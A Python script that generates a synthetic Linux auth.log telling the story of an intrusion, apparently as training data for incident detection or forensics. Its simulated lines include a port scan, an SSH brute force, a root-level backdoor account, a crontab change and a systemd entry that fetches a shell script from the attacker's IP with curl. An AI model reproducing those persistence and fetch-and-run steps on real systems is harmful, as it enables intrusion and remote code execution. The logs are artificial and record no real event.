import random
from datetime import datetime, timedelta

# Base time for the incident
base = datetime(2026, 9, 21, 8, 0, 0)

lines = []

def ts(dt):
    return dt.strftime("%b %d %H:%M:%S")

# Legitimate users
normal_users = ["alice", "bob", "carol", "david", "emma"]
internal_ips = ["10.0.1." + str(i) for i in range(20, 60)]
server = "web-prod-01"

# ---- PHASE 0: Normal baseline traffic (morning) ----
t = base
for i in range(60):
    u = random.choice(normal_users)
    ip = random.choice(internal_ips)
    lines.append((t, f"{ts(t)} {server} sshd[{random.randint(1000,9999)}]: Accepted password for {u} from {ip} port {random.randint(40000,60000)} ssh2"))
    t += timedelta(minutes=random.randint(1,4))

# ---- PHASE 1: Reconnaissance / port scan from attacker ----
attacker_ip = "45.148.10.77"
t = base + timedelta(hours=1, minutes=12)
for port in [21, 22, 23, 25, 80, 443, 3306, 3389, 8080]:
    lines.append((t, f"{ts(t)} {server} kernel: [UFW BLOCK] IN=eth0 OUT= SRC={attacker_ip} DST=10.0.1.10 PROTO=TCP SPT={random.randint(40000,60000)} DPT={port} SYN"))
    t += timedelta(seconds=random.randint(2,8))

# ---- PHASE 2: SSH brute force from attacker ----
t = base + timedelta(hours=1, minutes=25)
for i in range(48):
    u = random.choice(["root","admin","test","oracle","postgres","alice","user","ubuntu"])
    lines.append((t, f"{ts(t)} {server} sshd[{random.randint(1000,9999)}]: Failed password for {u} from {attacker_ip} port {random.randint(40000,60000)} ssh2"))
    t += timedelta(seconds=random.randint(1,5))

# ---- PHASE 3: Successful compromise ----
t = base + timedelta(hours=1, minutes=31)
lines.append((t, f"{ts(t)} {server} sshd[5521]: Accepted password for admin from {attacker_ip} port 52344 ssh2"))
t += timedelta(seconds=3)
lines.append((t, f"{ts(t)} {server} sshd[5521]: pam_unix(sshd:session): session opened for user admin by (uid=0)"))

# ---- PHASE 4: Privilege escalation & persistence ----
t += timedelta(seconds=random.randint(20,60))
lines.append((t, f"{ts(t)} {server} sudo:    admin : TTY=pts/0 ; PWD=/home/admin ; USER=root ; COMMAND=/bin/bash"))
t += timedelta(seconds=random.randint(10,30))
lines.append((t, f"{ts(t)} {server} useradd[6012]: new user: name=support, UID=0, GID=0, home=/home/support, shell=/bin/bash"))
t += timedelta(seconds=5)
lines.append((t, f"{ts(t)} {server} passwd[6015]: password changed for support"))
t += timedelta(seconds=random.randint(15,40))
lines.append((t, f"{ts(t)} {server} crontab[6120]: (root) REPLACE (root)"))
t += timedelta(seconds=8)
lines.append((t, f"{ts(t)} {server} systemd[1]: Started curl http://45.148.10.77/x.sh via /tmp/.update.sh"))

# ---- PHASE 5: Data exfiltration ----
t += timedelta(minutes=random.randint(2,5))
lines.append((t, f"{ts(t)} {server} kernel: [UFW ALLOW] IN= OUT=eth0 SRC=10.0.1.10 DST={attacker_ip} PROTO=TCP SPT=44122 DPT=443 LEN=1048576"))
t += timedelta(seconds=30)
lines.append((t, f"{ts(t)} {server} sshd[5521]: pam_unix(sshd:session): session closed for user admin"))

# ---- More normal traffic interleaved after ----
t2 = base + timedelta(hours=2)
for i in range(40):
    u = random.choice(normal_users)
    ip = random.choice(internal_ips)
    lines.append((t2, f"{ts(t2)} {server} sshd[{random.randint(1000,9999)}]: Accepted password for {u} from {ip} port {random.randint(40000,60000)} ssh2"))
    t2 += timedelta(minutes=random.randint(1,3))

# Sort all by timestamp
lines.sort(key=lambda x: x[0])

with open("auth.log", "w") as f:
    for _, line in lines:
        f.write(line + "\n")

print(f"Generated {len(lines)} log lines in auth.log")
